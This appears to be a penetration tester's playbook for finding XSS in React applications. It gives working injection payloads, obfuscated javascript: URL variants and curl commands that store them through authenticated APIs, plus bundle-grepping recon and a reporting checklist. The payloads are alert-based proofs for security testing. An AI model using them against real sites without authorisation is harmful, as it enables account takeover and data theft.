# React XSS Field Playbook

## Recon: Confirm React and the version

**When to use:** First step on any SPA/SSR target suspected of React — the escaping rules, and which URLs are blocked, differ by major version.

Actions:
1. Detect framework markers in the served HTML or bundles: `data-reactroot`, `id="root"` with `__NEXT_DATA__`, `/_next/static/`, `__remixContext`, `react-dom` strings.
2. Enumerate bundle URLs and grep them for version strings.
3. Read the `React.version` value from the console to pin the exact release.
4. Record whether the app is client-rendered (CSR), server-rendered (SSR), or RSC/Next.js App Router — SSR adds a `<script>` state sink and RSC adds Flight decoding.

```bash
curl -s https://target/ | grep -oE '/_next/static/[^"'"'"']*\.js|/assets/[^"'"'"']*\.js' | sort -u
curl -s https://target/ | grep -oE 'react[@/-]?[0-9]+\.[0-9]+\.[0-9]+' | sort -u
```

```js
// DevTools console
React.version                      // if React is exposed
document.querySelector('#__next')?.getAttribute('data-reactroot') !== null
```

Version behavior reference:

| React version | `javascript:` URL | Notes |
|---|---|---|
| 16.9 – 18.x | **Not blocked** (dev-only warning) | Executes on click |
| 19.x+ | **Blocked** | Attribute replaced with error string |
| 19.x+ | `findDOMNode` removed | Use only legacy builds |

## `dangerouslySetInnerHTML` sink

**When to use:** Any feature that preserves formatting — Markdown/rich-text rendering, CMS content, HTML returned by an API, WYSIWYG editor output.

Preconditions: untrusted data reaches `{{__html: value}}` without sanitization (or with a bypassable sanitizer such as DOMPurify with an older/misconfigured version).

Actions:
1. Enumerate every content feature that stores formatting. Candidates: profile/bio, comments, posts, product descriptions, email/HTML templates, error pages, "custom HTML" admin fields.
2. Send the raw event-handler payload, bypassing the client-side editor entirely.
3. Re-read the stored value from the API to confirm it was persisted verbatim (no server-side sanitizer).
4. If the output is sanitized, switch to the sanitizer-bypass corpus (mXSS, namespace confusion, `<svg><style>`, mutation-XSS, parser differentials) — do not stop at "it was escaped".
5. Confirm execution in the victim's context: check `document.domain`/cookie access in the alert, and verify with a marker payload that writes to the DOM.

```html
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<iframe src="javascript:alert(document.domain)"></iframe>
```

```bash
# Persist raw HTML straight into the API, bypassing any editor UI
curl -s -X POST https://target/api/profile \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <token>' \
  -d '{"bio":"<img src=x onerror=alert(document.domain)>"}'

# Confirm the server stored it unmodified
curl -s https://target/api/profile -H 'Authorization: Bearer <token>' | grep -o '<img src=x onerror[^<]*'
```

Verdict: stored value returned unmodified + executes in-page = confirmed DOM XSS.

## `javascript:` URLs in `href`, `src`, `action`, `formAction`, `xlinkHref`

**When to use:** Any user-controlled URL field — website link, avatar link, "return URL", social links, custom buttons, redirect targets.

Preconditions: React ≤ 18 for the URL to be directly executable; React 19 blocks the scheme only on attributes rendered by React.

Actions:
1. Store the scheme payload in every URL-like field, one field at a time.
2. Render the page and click the resulting link (React ≤ 18 requires a click; `javascript:` in `src` may fire without interaction depending on the element).
3. Inspect the rendered attribute in DevTools:
   - Value still `javascript:...` → not blocked by React (React ≤ 18 path).
   - Value contains `React has blocked a javascript: URL as a security precaution` → React's sanitizer ran (React 19 attribute path). This does **not** clear non-React paths.
4. Test scheme obfuscation against React 19's check, which strips leading C0 controls/spaces and tabs/newlines inside the scheme (mirroring the URL parser):

```text
javascript:alert(document.domain)
 javascript:alert(document.domain)
jav&#x09;ascript:alert(document.domain)
java&#x0A;script:alert(document.domain)
&#106;avascript:alert(document.domain)
JaVaScRiPt:alert(document.domain)
```

5. Verify in-browser whether the obfuscated variant actually navigates — a blocked attribute is not the same as an executed payload.
6. Check the `data:` scheme: React matches only `javascript:`, so `data:` URLs are **not** rejected by React's sanitizer. Browser restrictions, element type, and CSP may still prevent navigation/execution.

```html
<a href="javascript:alert(document.domain)">Click</a>
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Data link</a>
```

```bash
# Store a javascript: URL in a profile website field
curl -s -X POST https://target/api/settings \
  -H 'Content-Type: application/json' -H 'Authorization: Bearer <token>' \
  -d '{"website":"javascript:alert(document.domain)"}'
```

## Non-React URL sinks (`window.location`, `window.open`)

**When to use:** When the app assigns a user-controlled URL to a browser API instead of to a React attribute. React's React 19 protection does not apply here — this is DOM XSS in every version.

Actions:
1. Grep bundles for URL assignment sinks.
2. Find the input that feeds the value (redirect/return-URL parameters, "open external link" buttons).
3. Store the payload and trigger the action.

```bash
curl -s https://target/ | grep -oE '/[^"'"'"']*\.js' | sort -u | xargs -I{} sh -c \
  "curl -s https://target{} | grep -oE '.{60}(window\.location|window\.open|location\.href\s*=).{60}'"
```

```js
// Trigger without a click
window.location = 'javascript:alert(document.domain)'
```

## DOM escape hatches: refs, `findDOMNode`, direct HTML writes

**When to use:** Tooltips, labels, popups, notification toasts, and any component that grabs the native node and writes markup into it.

Preconditions: React ≤ 18 for `findDOMNode`; `createRef` in all versions.

Actions:
1. Search all bundles for the write primitives and the escape hatches.
2. Correlate each hit with the input that reaches it (usually a tooltip title, a toast message, a badge label).
3. Store the payload in the matching field and trigger the hover/click/toast.

```bash
curl -s https://target/ | grep -oE '/[^"'"'"']*\.js' | sort -u | xargs -I{} sh -c \
  "curl -s https://target{} | grep -oE '.{80}(innerHTML|outerHTML|insertAdjacentHTML|document\.write|findDOMNode).{80}'"
```

```js
// React <= 18 only
const node = ReactDOM.findDOMNode(this)
node.innerHTML = userValue
```

```html
<img src=x onerror=alert(document.domain)>
```

Note: `insertAdjacentHTML` and `outerHTML` do not execute `<script>` tags, but `onerror`/`onload` handlers still fire.

## Props injection via user-controlled objects

**When to use:** The app stores a settings/"custom attributes"/"display preferences" JSON blob and spreads it into an element (`<div {...prefs} />`) or passes it to `React.createElement(tag, prefs)`.

Preconditions: the injected props must land on an element that has **no children supplied by the app** — React rejects simultaneous `children` and `dangerouslySetInnerHTML`.

Actions:
1. Find the endpoint that accepts an object of preferences. Look for GET/PUT of `preferences`, `settings`, `customAttributes`, `uiConfig`.
2. Add keys the UI does not expose: `dangerouslySetInnerHTML`, `href`, `onClick`, `onMouseOver`, `style`, `src`.
3. Where a field expects a string, send an object/array and confirm it round-trips as JSON (type-confusion probe).
4. Load the page that renders the prefs and check whether the injected key takes effect.
5. Do not chase element injection through JSON: React elements are marked by a `$$typeof` `Symbol`, which JSON cannot express — the props route is the only one.

```json
{"dangerouslySetInnerHTML": {"__html": "<img src=x onerror=alert(document.domain)>"}}
{"href": "javascript:alert(document.domain)"}
{"onMouseOver": "alert(document.domain)"}
{"style": {"backgroundImage": "url(javascript:alert(document.domain))"}}
```

```bash
curl -s -X PUT https://target/api/me/preferences \
  -H 'Content-Type: application/json' -H 'Authorization: Bearer <token>' \
  -d '{"dangerouslySetInnerHTML":{"__html":"<img src=x onerror=alert(document.domain)>"}}'
```

Verdict: injected key echoed back in the preferences JSON **and** visibly rendered/executed.

## SSR serialized state in `<script>` blocks

**When to use:** Server-side rendered React apps that embed initial state as JSON inside a `<script>` tag (`__NEXT_DATA__`, `__remixContext`, `window.__INITIAL_STATE__`).

Preconditions: the block is built with plain `JSON.stringify()` rather than a `<`/`>`-escaping serializer.

Actions:
1. Fetch the raw HTML and locate `<script>` blocks holding state.
2. Store the payload terminator in a value that is reflected into that state (bio, title, name, error message).
3. Request the page and confirm the `</script>` appears verbatim in the HTML, breaking out of the block.
4. Check whether the injected markup executes; if the state is only parsed as JSON, look for whether the breakout turns into attacker-controlled script or only markup.

```json
{"bio": "</script><img src=x onerror=alert(document.domain)>"}
```

```bash
curl -s https://target/profile | grep -o '</script><img src=x onerror[^<]*'
curl -s https://target/profile | grep -oE '<script id="__NEXT_DATA__"[^>]*>.{0,400}'
```

Also test the escaped variants (`<\/script>`, `\u003c/script\u003e`) to determine which serializer the app uses.

## CSP and framing constraints

**When to use:** Before reporting confirmed XSS, and to explain blocked payloads.

Actions:
1. Read the `Content-Security-Policy` response header (and `<meta http-equiv>`).
2. If `script-src` lacks `'unsafe-inline'` and nonce-based scripts, inline handlers from injected markup are blocked — a blocked alert is not a failed exploit; use a CSP-bypass corpus and report the gap separately.
3. Note `frame-ancestors` when testing clickjacking-style delivery of the payload.

```bash
curl -sI https://target/ | grep -i 'content-security-policy\|x-frame-options'
```

## Reporting evidence checklist

| Sink | Proof artifact |
|---|---|
| `dangerouslySetInnerHTML` | Stored raw HTML in API response + executed marker |
| `javascript:` URL | Rendered attribute value pre-click + click result |
| React 19 block | Attribute text `React has blocked a javascript: URL as a security precaution` |
| `data:` URL | Attribute rendered as `data:text/html;...` + navigation result |
| Ref / `findDOMNode` | Bundle hit with the input field mapped to it |
| Props injection | Preferences JSON echoing injected key + rendered effect |
| SSR breakout | `</script>` present verbatim in the raw HTML response |

For every confirmed case, capture: the request (method, URL, headers, body), the response proving persistence, the rendered page state, the execution result, and the React version (which determines whether the finding is a React behavior or an application bug).
